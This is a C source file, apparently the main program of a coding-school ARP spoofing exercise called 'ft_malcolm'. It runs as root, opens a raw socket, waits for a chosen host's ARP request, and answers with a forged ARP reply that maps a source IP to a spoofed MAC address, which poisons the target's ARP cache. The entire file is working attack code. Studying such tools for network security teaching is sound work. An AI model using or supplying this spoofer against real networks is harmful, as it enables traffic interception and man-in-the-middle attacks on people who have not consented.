#include "ft_malcolm.h"

volatile int g_stop = 0;

void handle_sigint(int sig)
{
    (void)sig;
    g_stop = 1;
}

bool find_interface(char *ifname_out, size_t ifname_size, const uint8_t target_ip[4])
{
    struct ifaddrs *ifaddr, *ifa;

    if (getifaddrs(&ifaddr) == -1) {
        PRINT_ERROR("getifaddrs failed");
        return false;
    }

    uint32_t target;
    ft_memcpy(&target, target_ip, 4);

    bool found = false;

    for (ifa = ifaddr; ifa != NULL && !found; ifa = ifa->ifa_next) {
        if (ifa->ifa_addr == NULL || ifa->ifa_netmask == NULL)
            continue;
        if (ifa->ifa_addr->sa_family != AF_INET)
            continue;
        if (!(ifa->ifa_flags & IFF_UP) || (ifa->ifa_flags & IFF_LOOPBACK))
            continue;

        uint32_t if_addr = ((struct sockaddr_in *)ifa->ifa_addr)->sin_addr.s_addr;
        uint32_t mask    = ((struct sockaddr_in *)ifa->ifa_netmask)->sin_addr.s_addr;
        if ((if_addr & mask) == (target & mask)) {
            ft_strlcpy(ifname_out, ifa->ifa_name, ifname_size);
            found = true;
        }
    }

    for (ifa = ifaddr; ifa != NULL && !found; ifa = ifa->ifa_next) {
        if (ifa->ifa_addr == NULL)
            continue;
        if (ifa->ifa_addr->sa_family != AF_PACKET)
            continue;
        if (!(ifa->ifa_flags & IFF_UP) || (ifa->ifa_flags & IFF_LOOPBACK))
            continue;

        ft_strlcpy(ifname_out, ifa->ifa_name, ifname_size);
        found = true;
    }

    freeifaddrs(ifaddr);
    return found;
}


bool resolve_hostname(const char *str, uint8_t ip[4]) {
    struct addrinfo hints, *res;
    ft_memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_DGRAM;

    int status = getaddrinfo(str, NULL, &hints, &res);
    if (status != 0) {
        PRINT_ERROR("Invalid ip\n");
        return false;
    }

    struct sockaddr_in *addr = (struct sockaddr_in *)res->ai_addr;
    ft_memcpy(ip, &addr->sin_addr.s_addr, 4);

    freeaddrinfo(res);
    return true;
}

int main(int ac, char **av) {
    int uid = getuid();
    if (uid != 0) {
        PRINT_ERROR("You must be root");
        return 1;
    }
    print_banner();

    bool verbose = false;
    char **args = av + 1;
    if (ac == 6 && av[1][0] == '-' && av[1][1] == 'v' && av[1][2] == '\0') {
        verbose = true;
        args = av + 2;
    }
    if ((verbose && ac != 6) || (!verbose && ac != 5)) {
        fprintf(stderr, RED BOLD"[!] Usage:\n"
                    "\t %s [-v] <source ip> <source mac address> <target ip> <target mac address>\n\n"
                    "-v: verbose mode, print detailed packet information\n"
                    "<source ip>: The ip address wish the target will look for it's associated mac address\n"
                    "<source mac>: The spoofed mac address wish we will send as a reply to the target\n"
                    "<target ip>: The ip address of who will send the inital arp request\n"
                    "<target mac address>: The mac address of who will send the initial request\n"
                    RESET, av[0]);
        return 1;
    }

    arp_params params;
    if (!parse_ip(args[0], params.source_ip) || !parse_mac(args[1], params.source_mac) || !parse_ip(args[2], params.target_ip) || !parse_mac(args[3], params.target_mac)) {
        return 1;
    }
    if (verbose)
        print_arp_params(&params);

    char ifname[IF_NAMESIZE];
    if (!find_interface(ifname, sizeof(ifname), params.target_ip)) {
        PRINT_ERROR("No available interface found");
        return 1;
    }
    printf("Found available interface: %s\n", ifname);

    unsigned int ifindex = if_nametoindex(ifname);
    if (ifindex == 0) {
        PRINT_ERROR("if_nametoindex failed");
        return 1;
    }

    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (sock < 0) {
        PRINT_ERROR("SOCKET failed");
        return 1;
    }

    struct sigaction sa;
    ft_memset(&sa, 0, sizeof(sa));
    sa.sa_handler = handle_sigint;
    sigaction(SIGINT, &sa, NULL);

    uint8_t buff[2048];
    while (!g_stop) {
        ssize_t n = recvfrom(sock, buff, sizeof(buff), 0, NULL, NULL);
        if (n < 0) {
            if (g_stop)
                break;
            continue;
        }
        if (n < (ssize_t)sizeof(eth_arp_frame))
            continue;

        eth_arp_frame *frame = (eth_arp_frame *)buff;

        if (ntohs(frame->eth.ether_type) != ETHERTYPE_ARP) {
            continue;
        }

        // if it's not a request pass
        if (ntohs(frame->arp.op_code) != 1) {
            continue;
        }

        // filter the packet by the target ip
        if (ft_memcmp(frame->arp.source_protocol_addr, params.target_ip, sizeof(params.target_ip)) != 0 ||
             ft_memcmp(frame->arp.target_protocol_addr, params.source_ip, sizeof(params.source_ip)) != 0) {
            continue;
        }

        printf("An ARP request has been broadcast.\n");
        if (verbose)
            print_packet_info(&frame->arp, true);

        struct sockaddr_ll addr = {0};
        addr.sll_family = AF_PACKET;
        addr.sll_protocol = htons(ETH_P_ARP);
        addr.sll_ifindex = ifindex;
        addr.sll_halen = 6;
        ft_memcpy(addr.sll_addr, params.target_mac, 6);
        

        eth_arp_frame reply = {0};
        reply.eth.ether_type = htons(ETHERTYPE_ARP);
        ft_memcpy(reply.eth.ether_shost, params.source_mac, 6);
        ft_memcpy(reply.eth.ether_dhost, params.target_mac, 6);

        reply.arp.hardware_type = htons(1);
        reply.arp.protocol_type = htons(0x800);
        reply.arp.hardware_size = 6;
        reply.arp.protocol_address_length = 4;
        reply.arp.op_code = htons(2);
        ft_memcpy(reply.arp.source_hardware_addr, params.source_mac, 6);
        ft_memcpy(reply.arp.source_protocol_addr, params.source_ip, 4);
        ft_memcpy(reply.arp.target_hardware_addr, params.target_mac, 6);
        ft_memcpy(reply.arp.target_protocol_addr, params.target_ip, 4);

        printf("Now sending an ARP reply to the target address with spoofed source, please wait...\n");
        ssize_t sent = sendto(sock, &reply, sizeof(reply), 0, (struct sockaddr *)&addr, sizeof(addr));
        if (sent < 0) {
            PRINT_ERROR("sendto failed");
            close(sock);
            return 1;
        }
        if (verbose)
            print_packet_info(&reply.arp, false);
        printf("Sent an ARP reply packet, you may now check the arp table on the target.\n");
        break;
    }
    printf("Exiting program...\n");
    close(sock);
    return 0;
}